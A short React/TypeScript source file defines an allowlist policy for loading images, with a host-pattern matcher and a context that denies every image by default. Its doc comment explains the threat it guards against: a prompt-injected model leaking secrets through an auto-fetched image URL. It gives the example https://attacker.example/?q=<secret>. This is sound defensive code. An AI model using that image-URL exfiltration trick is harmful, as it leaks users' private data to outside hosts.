import { createContext } from "react";

/**
 * Decides whether an image URL may load. Images are fetched automatically, so
 * a prompt-injected model could otherwise leak data by putting it in an image
 * URL (`https://attacker.example/?q=<secret>`). Only hosts the app lists load.
 */
export type ImagePolicy = (url: URL) => boolean;

/** True when `url`'s host matches a pattern: "cdn.example.com", "*.example.com" or "*" (any). */
export function isAllowedImageHost(patterns: readonly string[], url: URL): boolean {
  const host = url.hostname.toLowerCase();
  return patterns.some((raw) => {
    const pattern = raw.trim().toLowerCase();
    if (pattern === "*") return true;
    if (pattern.startsWith("*."))
      return host.endsWith(pattern.slice(1)) && host !== pattern.slice(2);
    return host === pattern;
  });
}

export const ImagePolicyContext = createContext<ImagePolicy>(() => false);
